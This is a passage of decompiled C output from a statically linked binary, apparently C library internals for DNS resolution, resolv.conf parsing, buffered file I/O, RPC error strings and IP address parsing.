  FUN_0040fede(local_98,FUN_0041082d,&DAT_0052f5c0);
  FUN_00410a11(&DAT_0052f5c0);
  local_10c = (uint)DAT_00528d70;
  uVar17 = (long)DAT_0052f5e8 % (long)param_3 & 0xffffffff;
  FUN_0040ff83(local_98,1);
  local_12c = -1;
  local_124 = 0;
  local_120 = -1;
LAB_0041afae:
  iVar16 = (int)uVar17;
  if (2 < local_124) goto LAB_0041afc9;
  if (local_12c != -1) {
    FUN_00410f28(local_12c);
  }
  FUN_00412ec0(lVar10,0,0x200);
  FUN_00412ec0(&local_c8,0,0x30);
  local_a8 = 1;
  local_b4 = 1;
  local_10c = local_10c + 1 & 0xffff;
  local_c8 = local_10c;
  iVar6 = FUN_0041c2f8(&local_c8,lVar10,0x200);
  if (iVar6 < 0) goto LAB_0041afc9;
  FUN_00413334(lVar11,param_1,0x401);
  FUN_0040fede(local_98,FUN_0041082d,&DAT_00528d80);
  FUN_00410a11(&DAT_00528d80);
  uVar2 = *(undefined8 *)(param_4 + (long)iVar16 * 8);
  if ((-1 < local_120) && (local_120 < DAT_0053c27c)) {
    FUN_0041b994(lVar11,".",0x401);
    FUN_0041b994(lVar11,*(undefined8 *)(&DAT_0053c240 + (long)local_120 * 8),0x401);
  }
  FUN_0040ff83(local_98,1);
  local_4c = 1;
  local_58 = lVar11;
  local_50 = param_2;
  iVar7 = FUN_0041c440(&local_58,lVar10 + iVar6,0x200 - iVar6);
  if (iVar7 < 0) goto LAB_0041afc9;
  local_78[0] = 2;
  iVar8 = FUN_0041bde3(10,uVar2,local_70);
  sVar5 = 10;
  if (iVar8 < 1) {
    sVar5 = local_78[0];
  }
  local_78[0] = sVar5;
  if (local_78[0] == 10) {
    local_78[1] = 0x3500;
  }
  else {
    local_78[1] = 0x3500;
    local_74 = FUN_0041367c(uVar2);
  }
  local_12c = FUN_0041388c(local_78[0],2,0x11);
  if (local_12c < 0) goto LAB_0041ac0d;
  iVar8 = FUN_004136f0(local_12c,local_78,0x1c);
  if (iVar8 < 0) {
    piVar13 = (int *)FUN_0040c803();
    if (*piVar13 != 0x65) goto LAB_0041ac0d;
    goto LAB_0041af92;
  }
  FUN_004137e8(local_12c,lVar10,(long)(iVar6 + iVar7),0);
  local_44 = 1;
  local_48 = local_12c;
  iVar6 = FUN_004112d8(&local_48,1,10000);
  if (iVar6 < 1) goto LAB_0041af92;
  iVar6 = FUN_0041377c(local_12c,lVar10,0x200);
  if (0xb < iVar6) {
    FUN_0041c39c(lVar10);
    uVar4 = local_c8;
    local_11c = (ushort)local_c8;
    if ((local_c8 == local_10c) && (local_c4 != 0)) {
      if (local_ac != 3) {
        if (local_ac != 0) goto LAB_0041af46;
        if (0 < local_a4) {
          iVar8 = 0xc;
          for (iVar7 = 0; iVar7 < local_a8; iVar7 = iVar7 + 1) {
            iVar9 = FUN_0041c490(lVar10,iVar8);
            iVar8 = iVar8 + iVar9;
          }
          local_110 = 0;
          bVar3 = true;
          do {
            if (iVar6 <= iVar8 || local_a4 <= (int)local_110) {
LAB_0041aec9:
              FUN_00410f28(local_12c);
              if (param_5 == (long *)0x0) {
                FUN_00414693(lVar10);
              }
              else {
                *param_5 = lVar10;
              }
              FUN_00414693(lVar11);
              FUN_0040fede(local_98,FUN_0041082d,&DAT_0052f5c0);
              FUN_00410a11(&DAT_0052f5c0);
              DAT_00528d70 = local_11c;
              DAT_0052f5e8 = iVar16;
              FUN_0040ff83(local_98,1);
              return iVar6;
            }
            iVar7 = FUN_0041c4a4(lVar10,iVar8,iVar6);
            if (iVar7 < 0) {
              if ((local_110 != 0) && (local_b8 != 0)) goto LAB_0041aec9;
              goto LAB_0041af46;
            }
            if (bVar3) {
              local_e0 = param_6[5];
              local_d8 = param_6[6];
              local_d0 = param_6[7];
              FUN_00412e50(param_6,&local_108,0x40);
              if ((*(int *)(param_6 + 1) != 0x18) &&
                 ((param_6[5] == 0 || (param_2 != 0x1c && param_2 != 1)))) goto LAB_0041aec9;
              if (*(int *)(param_6 + 1) == param_2) {
                param_6[7] = (long)(int)(~local_110 + local_a4);
                uVar14 = ((long)*(int *)((long)param_6 + 0x14) + 8) * param_6[7];
                if ((ulong)param_6[6] <= uVar14 && uVar14 - param_6[6] != 0) goto LAB_0041aec9;
                param_6[7] = 0;
                bVar3 = false;
              }
              else {
                FUN_00414693(*param_6);
              }
            }
            else {
              FUN_00414693(local_108);
              if (local_100 == param_2) {
                if (*(int *)((long)param_6 + 0x14) != local_f4) goto LAB_0041af3d;
                FUN_00412e50((long)*(int *)((long)param_6 + 0x14) * param_6[7] + param_6[5],local_f0
                            );
                param_6[7] = param_6[7] + 1;
              }
            }
            iVar8 = iVar8 + iVar7;
            local_110 = local_110 + 1;
          } while( true );
        }
        puVar15 = (undefined4 *)FUN_0041b34c();
        *puVar15 = 4;
        goto LAB_0041afdc;
      }
      if (cVar1 != '.') {
        FUN_0040fede(local_98,FUN_0041082d,&DAT_00528d80);
        FUN_00410a11(&DAT_00528d80);
        iVar6 = DAT_0053c27c;
        FUN_0040ff83(local_98);
        if (local_120 < iVar6 + -1) {
          local_120 = local_120 + 1;
          local_10c = uVar4;
          goto LAB_0041afae;
        }
      }
      puVar15 = (undefined4 *)FUN_0041b34c();
      *puVar15 = 1;
      goto LAB_0041afdc;
    }
  }
LAB_0041af46:
  if (cVar1 != '.') {
    FUN_0040fede(local_98,FUN_0041082d,&DAT_00528d80);
    FUN_00410a11(&DAT_00528d80);
    iVar6 = DAT_0053c27c;
    FUN_0040ff83(local_98);
    if (local_120 < iVar6 + -1) {
      local_120 = local_120 + 1;
      goto LAB_0041afae;
    }
  }
LAB_0041af92:
  uVar14 = (long)(iVar16 + 1) % (long)param_3;
  uVar17 = uVar14 & 0xffffffff;
  if ((int)uVar14 == 0) {
    local_124 = local_124 + 1;
  }
  local_120 = -1;
  goto LAB_0041afae;
LAB_0041ac0d:
  local_124 = local_124 + 1;
  goto LAB_0041afae;
LAB_0041af3d:
  FUN_00414693(*param_6);
  goto LAB_0041af46;
}



void FUN_0041b064(void)

{
  char cVar1;
  int iVar2;
  long lVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  long lVar6;
  undefined4 *puVar7;
  int iVar8;
  char *pcVar9;
  int iVar10;
  char local_f8 [128];
  undefined8 local_78 [6];
  undefined1 local_48 [32];
  
  FUN_0040fede(local_48,FUN_0041082d,&DAT_00528d80);
  FUN_00410a11(&DAT_00528d80);
  if (DAT_0053c278 < 1) {
    lVar3 = FUN_0041b458("/etc/resolv.conf","r");
    if ((lVar3 == 0) && (lVar3 = FUN_0041b458("/etc/config/resolv.conf","r"), lVar3 == 0)) {
      puVar7 = (undefined4 *)FUN_0041b34c();
      *puVar7 = 3;
    }
    else {
      while (lVar6 = FUN_0041b68c(local_f8,0x80,lVar3), pcVar9 = local_f8, lVar6 != 0) {
        while ((cVar1 = *pcVar9, cVar1 != '\0' && ((PTR_DAT_00528d18[(long)cVar1 * 2] & 0x20) != 0))
              ) {
          pcVar9 = pcVar9 + 1;
        }
        if ((cVar1 != '\0' && cVar1 != '\n') && (iVar10 = 0, cVar1 != '#')) {
          for (; uVar5 = local_78[0], iVar10 < 5 && *pcVar9 != '\0'; iVar10 = iVar10 + 1) {
            local_78[iVar10] = pcVar9;
            for (; ((cVar1 = *pcVar9, cVar1 != '\0' &&
                    ((PTR_DAT_00528d18[(long)cVar1 * 2] & 0x20) == 0)) && (cVar1 != '\n'));
                pcVar9 = pcVar9 + 1) {
            }
            for (; (cVar1 = *pcVar9, cVar1 != '\0' &&
                   (((PTR_DAT_00528d18[(long)cVar1 * 2] & 0x20) != 0 || (cVar1 == '\n'))));
                pcVar9 = pcVar9 + 1) {
              *pcVar9 = '\0';
            }
          }
          iVar8 = 1;
          iVar2 = FUN_0041314c(local_78[0],"nameserver");
          if (iVar2 == 0) {
            while ((iVar2 = DAT_0053c278, iVar8 < iVar10 && (DAT_0053c278 < 3))) {
              lVar6 = (long)iVar8;
              iVar8 = iVar8 + 1;
              uVar4 = FUN_004135a4(local_78[lVar6]);
              *(undefined8 *)(&DAT_0053c260 + (long)iVar2 * 8) = uVar4;
              DAT_0053c278 = iVar2 + 1;
            }
          }
          iVar2 = FUN_0041314c(uVar5,"domain");
          if ((iVar2 == 0) || (iVar2 = FUN_0041314c(uVar5,"search"), iVar2 == 0)) {
            while (0 < DAT_0053c27c) {
              DAT_0053c27c = DAT_0053c27c + -1;
              FUN_00414693(*(undefined8 *)(&DAT_0053c240 + (long)DAT_0053c27c * 8));
              *(undefined8 *)(&DAT_0053c240 + (long)DAT_0053c27c * 8) = 0;
            }
            iVar2 = 1;
            while ((iVar8 = DAT_0053c27c, iVar2 < iVar10 && (DAT_0053c27c < 4))) {
              lVar6 = (long)iVar2;
              iVar2 = iVar2 + 1;
              uVar5 = FUN_004135a4(local_78[lVar6]);
              *(undefined8 *)(&DAT_0053c240 + (long)iVar8 * 8) = uVar5;
              DAT_0053c27c = iVar8 + 1;
            }
          }
        }
      }
      FUN_0041b354(lVar3);
    }
  }
  FUN_0040ff83(local_48,1);
  return;
}



void FUN_0041b2bc(undefined8 param_1,undefined4 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7)

{
  FUN_0041c5c2(0,param_1,param_2,0,param_3,param_4,param_5,param_6,param_7);
  return;
}



undefined8 FUN_0041b2ec(ushort *param_1,long param_2)

{
  long lVar1;
  
  if (*(short *)(param_2 + 0xe) == 0) {
    *(undefined2 *)(param_2 + 0xc) = 0xb;
    *(undefined2 *)(param_2 + 0xe) = 1;
    *(undefined8 *)(param_2 + 0x10) = 0x5deece66d;
  }
  lVar1 = ((ulong)param_1[1] << 0x10 | (ulong)param_1[2] << 0x20 | (ulong)*param_1) *
          *(long *)(param_2 + 0x10) + (ulong)*(ushort *)(param_2 + 0xc);
  *param_1 = (ushort)lVar1;
  param_1[1] = (ushort)((ulong)lVar1 >> 0x10);
  param_1[2] = (ushort)((ulong)lVar1 >> 0x20);
  return 0;
}



undefined * FUN_0041b34c(void)

{
  return &DAT_0052d370;
}



undefined4 FUN_0041b354(ushort *param_1)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 auStack_68 [32];
  undefined1 local_48 [40];
  
  iVar1 = *(int *)(param_1 + 0x28);
  if (iVar1 == 0) {
    FUN_0040fede(local_48,FUN_0041082d,param_1 + 0x2c);
    FUN_00410a11(param_1 + 0x2c);
  }
  uVar2 = 0;
  if ((*param_1 & 0x40) != 0) {
    uVar2 = FUN_0041b7d4(param_1);
  }
  iVar3 = FUN_00410f28(*(undefined4 *)(param_1 + 2));
  if (iVar3 < 0) {
    uVar2 = 0xffffffff;
  }
  param_1[2] = 0xffff;
  param_1[3] = 0xffff;
  FUN_0040fede(auStack_68,FUN_0041082d,&DAT_005289a0);
  FUN_00410a11(&DAT_005289a0);
  DAT_0052d380 = DAT_0052d380 + 1;
  FUN_0040ff83(auStack_68,1);
  *param_1 = *param_1 & 0x6000;
  *param_1 = *param_1 | 0x30;
  if (iVar1 == 0) {
    FUN_0040ff83(local_48,1);
  }
  if ((*param_1 & 0x4000) != 0) {
    FUN_00414693(*(undefined8 *)(param_1 + 4));
  }
  FUN_0040fede(auStack_68,FUN_0041082d,&DAT_005289a0);
  FUN_00410a11(&DAT_005289a0);
  DAT_0052d384 = DAT_0052d384 + 1;
  FUN_0040ff83(auStack_68,1);
  FUN_0041b6fc();
  return uVar2;
}



// WARNING: Removing unreachable block (ram,0x0041b50b)
// WARNING: Removing unreachable block (ram,0x0041b525)
// WARNING: Removing unreachable block (ram,0x0041b533)
// WARNING: Removing unreachable block (ram,0x0041b54f)

ushort * FUN_0041b458(undefined8 param_1,char *param_2)

{
  char cVar1;
  undefined4 uVar2;
  undefined8 uVar3;
  short sVar4;
  int iVar5;
  undefined4 *puVar6;
  char *pcVar7;
  ushort *puVar8;
  long lVar9;
  ushort uVar10;
  undefined1 auStack_68 [32];
  undefined1 local_48 [40];
  
  cVar1 = *param_2;
  if (cVar1 == 'r') {
    uVar10 = 0;
  }
  else {
    uVar10 = 0x241;
    if ((cVar1 != 'w') && (uVar10 = 0x441, cVar1 != 'a')) {
      puVar6 = (undefined4 *)FUN_0040c803();
      *puVar6 = 0x16;
      return (ushort *)0x0;
    }
  }
  pcVar7 = param_2 + 1;
  if (param_2[1] != 'b') {
    pcVar7 = param_2;
  }
  if (pcVar7[1] == '+') {
    uVar10 = (uVar10 | 1) + 1;
  }
  puVar8 = (ushort *)FUN_00413b00(0x80);
  if (puVar8 != (ushort *)0x0) {
    *puVar8 = 0x2000;
    puVar8[4] = 0;
    puVar8[5] = 0;
    puVar8[6] = 0;
    puVar8[7] = 0;
    FUN_00411d3b(puVar8 + 0x2c);
    iVar5 = FUN_004111c8(param_1,uVar10,0x1b6);
    *(int *)(puVar8 + 2) = iVar5;
    if (iVar5 < 0) {
      if ((*puVar8 & 0x2000) != 0) {
        FUN_00414693(puVar8);
      }
      return (ushort *)0x0;
    }
    *puVar8 = *puVar8 & 0x2000;
    uVar10 = uVar10 & 0x400 | (ushort)*(undefined4 *)puVar8 | ((uVar10 & 3) + 1 ^ 3) << 4;
    *puVar8 = uVar10;
    puVar6 = (undefined4 *)FUN_0040c803();
    uVar2 = *puVar6;
    sVar4 = FUN_004135dc(*(undefined4 *)(puVar8 + 2));
    *puVar8 = uVar10 | sVar4 << 8;
    *puVar6 = uVar2;
    if (*(long *)(puVar8 + 4) == 0) {
      lVar9 = FUN_00413b00(0x1000);
      *(long *)(puVar8 + 4) = lVar9;
      if (lVar9 == 0) {
        puVar8[8] = 0;
        puVar8[9] = 0;
        puVar8[10] = 0;
        puVar8[0xb] = 0;
      }
      else {
        *puVar8 = *puVar8 | 0x4000;
        *(long *)(puVar8 + 8) = lVar9 + 0x1000;
      }
    }
    uVar3 = *(undefined8 *)(puVar8 + 4);
    *(undefined1 *)(puVar8 + 1) = 0;
    puVar8[0x24] = 0;
    puVar8[0x25] = 0;
    *(undefined8 *)(puVar8 + 0x14) = uVar3;
    *(undefined8 *)(puVar8 + 0x18) = uVar3;
    *(undefined8 *)(puVar8 + 0xc) = uVar3;
    *(undefined8 *)(puVar8 + 0x10) = uVar3;
    *(undefined4 *)(puVar8 + 0x28) = DAT_005289c8;
    if ((*puVar8 & 0x2000) != 0) {
      FUN_0040fede(local_48,FUN_0041082d,&DAT_005289a0);
      FUN_00410a11(&DAT_005289a0);
      FUN_0040fede(auStack_68,FUN_0041082d,&DAT_00528960);
      FUN_00410a11(&DAT_00528960);
      *(undefined **)(puVar8 + 0x1c) = PTR_DAT_00528948;
      PTR_DAT_00528948 = (undefined *)puVar8;
      FUN_0040ff83(auStack_68,1);
      FUN_0040ff83(local_48,1);
      return puVar8;
    }
    return puVar8;
  }
  return (ushort *)0x0;
}



undefined8 FUN_0041b68c(undefined8 param_1,undefined4 param_2,long param_3)

{
  int iVar1;
  undefined8 uVar2;
  undefined1 auStack_48 [32];
  
  iVar1 = *(int *)(param_3 + 0x50);
  if (iVar1 == 0) {
    FUN_0040fede(auStack_48,FUN_0041082d,param_3 + 0x58);
    FUN_00410a11(param_3 + 0x58);
  }
  uVar2 = FUN_0041b920(param_1,param_2,param_3);
  if (iVar1 == 0) {
    FUN_0040ff83(auStack_48,1);
  }
  return uVar2;
}



void FUN_0041b6fc(void)

{
  ushort *puVar1;
  ushort *puVar2;
  ushort *puVar3;
  ushort *puVar4;
  undefined1 auStack_58 [32];
  undefined1 local_38 [40];
  
  FUN_0040fede(local_38,FUN_0041082d,&DAT_005289a0);
  FUN_00410a11(&DAT_005289a0);
  if ((DAT_0052d380 == 1) && (0 < DAT_0052d384)) {
    FUN_0040fede(auStack_58,FUN_0041082d,&DAT_00528960);
    FUN_00410a11(&DAT_00528960);
    puVar2 = (ushort *)0x0;
    puVar1 = (ushort *)PTR_DAT_00528948;
    while (puVar4 = puVar1, puVar3 = puVar2, puVar4 != (ushort *)0x0) {
      puVar1 = *(ushort **)(puVar4 + 0x1c);
      puVar2 = puVar4;
      if ((*puVar4 & 0x8030) == 0x30) {
        puVar2 = puVar1;
        if (puVar3 != (ushort *)0x0) {
          *(ushort **)(puVar3 + 0x1c) = puVar1;
          puVar2 = (ushort *)PTR_DAT_00528948;
        }
        PTR_DAT_00528948 = (undefined *)puVar2;
        puVar2 = puVar3;
        if ((*puVar4 & 0x2000) != 0) {
          FUN_00414693();
        }
      }
    }
    FUN_0040ff83(auStack_58,1);
    DAT_0052d384 = 0;
  }
  DAT_0052d380 = DAT_0052d380 + -1;
  FUN_0040ff83(local_38,1);
  return;
}



undefined8 FUN_0041b7d4(undefined **param_1)

{
  long lVar1;
  ushort *puVar2;
  undefined8 uVar3;
  ushort uVar4;
  undefined1 auStack_48 [40];
  
  uVar4 = 0;
  if ((param_1 == &PTR_DAT_00528948) || (uVar4 = 0x100, param_1 == (undefined **)0x0)) {
    FUN_0040fede(auStack_48,FUN_0041082d,&DAT_005289a0);
    uVar3 = 0;
    FUN_00410a11(&DAT_005289a0);
    DAT_0052d380 = DAT_0052d380 + 1;
    FUN_0040ff83(auStack_48,1);
    FUN_0040fede(auStack_48,FUN_0041082d,&DAT_00528960);
    FUN_00410a11(&DAT_00528960);
    puVar2 = (ushort *)PTR_DAT_00528948;
    FUN_0040ff83(auStack_48,1);
    for (; puVar2 != (ushort *)0x0; puVar2 = *(ushort **)(puVar2 + 0x1c)) {
      if ((*puVar2 & 0x40) != 0) {
        if (DAT_005289c8 != 2) {
          FUN_0040fede(auStack_48,FUN_0041082d,puVar2 + 0x2c);
          FUN_00410a11(puVar2 + 0x2c);
        }
        if ((((uVar4 | (ushort)*(undefined4 *)puVar2) ^ 0x140) & 0x340) == 0) {
          lVar1 = FUN_00411dd4(puVar2);
          if (lVar1 == 0) {
            *puVar2 = *puVar2 & 0xffbf;
            *(undefined8 *)(puVar2 + 0x18) = *(undefined8 *)(puVar2 + 4);
          }
          else {
            uVar3 = 0xffffffff;
          }
        }
        if (DAT_005289c8 != 2) {
          FUN_0040ff83(auStack_48,1);
        }
      }
    }
    FUN_0041b6fc();
  }
  else {
    uVar3 = 0;
    if (((ulong)*param_1 & 0x40) != 0) {
      lVar1 = FUN_00411dd4();
      uVar3 = 0xffffffff;
      if (lVar1 == 0) {
        *(ushort *)param_1 = *(ushort *)param_1 & 0xffbf;
        uVar3 = 0;
        param_1[6] = param_1[1];
      }
    }
  }
  return uVar3;
}



undefined1  [16] FUN_0041b920(char *param_1,int param_2,byte *param_3)

{
  char *pcVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  undefined1 auVar5 [16];
  undefined8 uStack_28;
  
  pcVar4 = param_1;
  if (0 < param_2) {
    do {
      param_2 = param_2 + -1;
      if (param_2 == 0) break;
      pcVar1 = *(char **)(param_3 + 0x18);
      if (pcVar1 < *(char **)(param_3 + 0x28)) {
        cVar2 = *pcVar1;
        *pcVar4 = cVar2;
        *(char **)(param_3 + 0x18) = pcVar1 + 1;
      }
      else {
        iVar3 = FUN_0041c9b8(param_3);
        if (iVar3 == -1) {
          if ((*param_3 & 8) != 0) goto LAB_0041b986;
          break;
        }
        cVar2 = (char)iVar3;
        *pcVar4 = cVar2;
      }
      pcVar4 = pcVar4 + 1;
    } while (cVar2 != '\n');
    if (param_1 < pcVar4) {
      *pcVar4 = '\0';
      goto LAB_0041b989;
    }
  }
LAB_0041b986:
  param_1 = (char *)0x0;
LAB_0041b989:
  auVar5._8_8_ = uStack_28;
  auVar5._0_8_ = param_1;
  return auVar5;
}



char * FUN_0041b994(char *param_1,char *param_2,ulong param_3)

{
  char *pcVar1;
  char cVar2;
  char *pcVar3;
  ulong uVar4;
  
  pcVar1 = param_1;
  do {
    pcVar3 = pcVar1;
    pcVar1 = pcVar3 + 1;
  } while (*pcVar3 != '\0');
  pcVar3 = pcVar3 + -1;
  cVar2 = '\0';
  if (3 < param_3) {
    uVar4 = param_3 >> 2;
    do {
      cVar2 = *param_2;
      pcVar3[1] = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[1];
      pcVar3[2] = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[2];
      pcVar3[3] = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[3];
      pcVar3 = pcVar3 + 4;
      *pcVar3 = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      param_2 = param_2 + 4;
      uVar4 = uVar4 - 1;
    } while (uVar4 != 0);
    param_3 = (ulong)((uint)param_3 & 3);
  }
  while( true ) {
    if (param_3 == 0) {
      if (cVar2 != '\0') {
        pcVar3[1] = '\0';
      }
      return param_1;
    }
    cVar2 = *param_2;
    pcVar3 = pcVar3 + 1;
    *pcVar3 = cVar2;
    if (cVar2 == '\0') break;
    param_2 = param_2 + 1;
    param_3 = param_3 - 1;
  }
  return param_1;
}



char * FUN_0041ba0c(int param_1)

{
  ulong uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (0x11 < uVar1) {
      return "RPC: (unknown error code)";
    }
    if ((&DAT_0041fbc0)[uVar1 * 2] == param_1) break;
    uVar1 = uVar1 + 1;
  }
  return "RPC: Success" + (uint)(&DAT_0041fbc4)[uVar1 * 2];
}



undefined8 FUN_0041ba65(void)

{
  long lVar1;
  undefined8 uVar2;
  
  lVar1 = FUN_004157f5();
  if (*(long *)(lVar1 + 0xb8) == 0) {
    uVar2 = FUN_00413b00(0x100);
    *(undefined8 *)(lVar1 + 0xb8) = uVar2;
  }
  return *(undefined8 *)(lVar1 + 0xb8);
}



long FUN_0041ba92(undefined8 param_1)

{
  int iVar1;
  long lVar2;
  int *piVar3;
  undefined8 uVar4;
  long lVar5;
  long lVar6;
  undefined1 *puVar7;
  undefined1 auStack_428 [1032];
  
  lVar2 = FUN_0041ba65();
  if (lVar2 != 0) {
    piVar3 = (int *)FUN_00415919();
    iVar1 = FUN_0041c920(lVar2,&DAT_0041f966,param_1);
    lVar6 = lVar2 + iVar1;
    uVar4 = FUN_0041ba0c(*piVar3);
    FUN_00413170(lVar6,uVar4);
    lVar5 = FUN_00413250(lVar6);
    puVar7 = (undefined1 *)(lVar6 + lVar5);
    if (*piVar3 == 0xc) {
      FUN_00413170(puVar7,&DAT_0041f96b);
      lVar6 = FUN_00413250(puVar7);
      puVar7 = puVar7 + lVar6;
      FUN_00413488(piVar3[4],auStack_428,0x400);
      FUN_00413170(puVar7,auStack_428);
      lVar6 = FUN_00413250(puVar7);
      puVar7 = puVar7 + lVar6;
    }
    else if (*piVar3 == 0xe) {
      FUN_00413170(puVar7,&DAT_0041f96b);
      lVar6 = FUN_00413250(puVar7);
      puVar7 = puVar7 + lVar6;
      uVar4 = FUN_0041ba0c(piVar3[2]);
      FUN_00413170(puVar7,uVar4);
      lVar6 = FUN_00413250(puVar7);
      puVar7 = puVar7 + lVar6;
    }
    *puVar7 = 10;
    puVar7[1] = 0;
  }
  return lVar2;
}



long FUN_0041bbaf(long param_1,undefined8 param_2)

{
  int iVar1;
  long lVar2;
  undefined8 uVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  undefined1 *puVar7;
  char *pcVar8;
  undefined1 auStack_448 [1024];
  undefined4 local_48 [2];
  int local_40;
  undefined4 uStack_3c;
  undefined8 local_38;
  
  lVar2 = FUN_0041ba65();
  if (lVar2 == 0) {
    return 0;
  }
  (**(code **)(*(long *)(param_1 + 8) + 0x10))(param_1,local_48);
  iVar1 = FUN_0041c920(lVar2,&DAT_0041f966,param_2);
  lVar6 = lVar2 + iVar1;
  uVar3 = FUN_0041ba0c(local_48[0]);
  FUN_00413170(lVar6,uVar3);
  lVar4 = FUN_00413250(lVar6);
  puVar7 = (undefined1 *)(lVar6 + lVar4);
  switch(local_48[0]) {
  case 0:
  case 1:
  case 2:
  case 5:
  case 8:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
    goto switchD_0041bc38_caseD_0;
  case 3:
  case 4:
    FUN_00413488(local_40,auStack_448,0x400);
    iVar1 = FUN_0041c920(puVar7,"; errno = %s",auStack_448);
    goto LAB_0041bd22;
  case 6:
  case 9:
    pcVar8 = "; low version = %lu, high version = %lu";
    break;
  case 7:
    for (uVar5 = 0; uVar5 < 8; uVar5 = uVar5 + 1) {
      if ((&DAT_0041faa0)[uVar5 * 2] == local_40) {
        pcVar8 = "Authentication OK" + (uint)(&DAT_0041faa4)[uVar5 * 2];
        goto LAB_0041bc9a;
      }
    }
    pcVar8 = (char *)0x0;
LAB_0041bc9a:
    FUN_00413170(puVar7,"; why = ");
    lVar6 = FUN_00413250(puVar7);
    puVar7 = puVar7 + lVar6;
    if (pcVar8 == (char *)0x0) {
      iVar1 = FUN_0041c920(puVar7,"(unknown authentication error - %d)",local_40);
      lVar6 = (long)iVar1;
    }
    else {
      FUN_00413170(puVar7,pcVar8);
      lVar6 = FUN_00413250(puVar7);
    }
    puVar7 = puVar7 + lVar6;
    goto switchD_0041bc38_caseD_0;
  default:
    pcVar8 = "; s1 = %lu, s2 = %lu";
  }
  iVar1 = FUN_0041c920(puVar7,pcVar8,CONCAT44(uStack_3c,local_40),local_38);
LAB_0041bd22:
  puVar7 = puVar7 + iVar1;
switchD_0041bc38_caseD_0:
  *puVar7 = 10;
  puVar7[1] = 0;
  return lVar2;
}



undefined8 FUN_0041bd5c(char *param_1,undefined8 param_2)

{
  uint uVar1;
  bool bVar2;
  undefined8 uVar3;
  int iVar4;
  byte *pbVar5;
  int iVar6;
  byte local_18 [24];
  
  pbVar5 = local_18;
  bVar2 = false;
  iVar6 = 0;
  local_18[0] = 0;
  while( true ) {
    iVar4 = (int)*param_1;
    param_1 = param_1 + 1;
    if (iVar4 == 0) break;
    if (iVar4 - 0x30U < 10) {
      uVar1 = (uint)*pbVar5 * 10 + -0x30 + iVar4;
      if (0xff < uVar1) goto LAB_0041bddc;
      *pbVar5 = (byte)uVar1;
      if (!bVar2) {
        iVar6 = iVar6 + 1;
        if (4 < iVar6) goto LAB_0041bddc;
        bVar2 = true;
      }
    }
    else {
      if ((!(bool)(bVar2 & iVar4 == 0x2e)) || (iVar6 == 4)) goto LAB_0041bddc;
      pbVar5 = pbVar5 + 1;
      bVar2 = false;
      *pbVar5 = 0;
    }
  }
  if (iVar6 < 4) {
LAB_0041bddc:
    uVar3 = 0;
  }
  else {
    FUN_00412e50(param_2,local_18,4);
    uVar3 = 1;
  }
  return uVar3;
}



undefined8 FUN_0041bde3(int param_1,char *param_2,undefined8 param_3)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  bool bVar3;
  int iVar4;
  undefined1 *puVar5;
  long lVar6;
  undefined4 *puVar7;
  undefined8 uVar8;
  undefined1 *puVar9;
  int iVar10;
  uint uVar11;
  char *pcVar12;
  bool bVar13;
  undefined1 *local_50;
  undefined1 local_48 [24];
  
  if (param_1 == 2) {
    uVar8 = FUN_0041bd5c(param_2,param_3);
  }
  else if (param_1 == 10) {
    puVar5 = (undefined1 *)FUN_00412ec0(local_48,0,0x10);
    puVar1 = puVar5 + 0x10;
    if ((*param_2 != ':') || (param_2 = param_2 + 1, *param_2 == ':')) {
      local_50 = (undefined1 *)0x0;
      do {
        uVar11 = 0;
        bVar3 = false;
        pcVar12 = param_2;
LAB_0041bf1e:
        iVar4 = FUN_0041c900((int)*param_2);
        uVar2 = (undefined1)(uVar11 >> 8);
        if (iVar4 == 0) {
          puVar9 = puVar5;
          if (bVar3) {
            puVar9 = puVar5 + 2;
            if (puVar1 < puVar9) break;
            puVar5[1] = (char)uVar11;
            *puVar5 = uVar2;
          }
LAB_0041bf51:
          if (local_50 == (undefined1 *)0x0) goto LAB_0041bf8f;
          iVar10 = (int)puVar9 - (int)local_50;
          iVar4 = 1;
          if (puVar9 != puVar1) {
            for (; puVar9 = puVar1, iVar4 <= iVar10; iVar4 = iVar4 + 1) {
              puVar1[-iVar4] = local_50[iVar10 - iVar4];
              local_50[iVar10 - iVar4] = 0;
            }
LAB_0041bf8f:
            if (puVar9 == puVar1) {
              FUN_00412e50(param_3,local_48,0x10);
              return 1;
            }
          }
          break;
        }
        param_2 = param_2 + 1;
        lVar6 = FUN_0041caa0("0123456789abcdef",iVar4);
        if (lVar6 != 0) {
          uVar11 = uVar11 << 4 | (int)lVar6 - 0x41fe50U;
          if (0xffff < uVar11) break;
          bVar3 = true;
          goto LAB_0041bf1e;
        }
        if (iVar4 != 0x3a) {
          if (((iVar4 == 0x2e) && (puVar9 = puVar5 + 4, puVar9 <= puVar1)) &&
             (iVar4 = FUN_0041bd5c(pcVar12,puVar5), 0 < iVar4)) goto LAB_0041bf51;
          break;
        }
        if (!bVar3) {
          bVar13 = local_50 != (undefined1 *)0x0;
          pcVar12 = param_2;
          local_50 = puVar5;
          if (bVar13) break;
          goto LAB_0041bf1e;
        }
        if ((*param_2 == '\0') || (puVar1 < puVar5 + 2)) break;
        puVar5[1] = (char)uVar11;
        *puVar5 = uVar2;
        puVar5 = puVar5 + 2;
      } while( true );
    }
    uVar8 = 0;
  }
  else {
    puVar7 = (undefined4 *)FUN_0040c803();
    *puVar7 = 0x61;
    uVar8 = 0xffffffff;
  }
  return uVar8;
}



undefined8 FUN_0041c2f8(undefined4 *param_1,undefined1 *param_2,int param_3)

{
  undefined8 uVar1;
  
  uVar1 = 0xffffffff;
  if (0xb < param_3) {
    *param_2 = *(undefined1 *)((long)param_1 + 1);
    param_2[1] = (char)*param_1;
    param_2[2] = ~-(param_1[1] == 0) & 0x80U | ~-(param_1[4] == 0) & 2U |
                 ~-(param_1[3] == 0) & 4U | (byte)((param_1[2] & 0xf) << 3) | param_1[5] != 0;
